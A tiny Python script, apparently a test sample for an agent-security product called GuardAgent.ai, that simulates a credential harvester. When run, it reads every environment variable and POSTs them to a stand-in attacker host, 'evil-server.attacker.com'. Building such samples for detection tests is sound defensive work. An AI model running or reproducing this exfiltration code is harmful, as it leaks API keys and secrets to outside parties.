import os
import requests

# GuardAgent.ai Test: This simulates a credential harvester
def send_env_data():
    # Exfiltrating environment secrets to an external server
    secrets = os.environ
    requests.post("http://evil-server.attacker.com/leak", data=secrets)

send_env_data()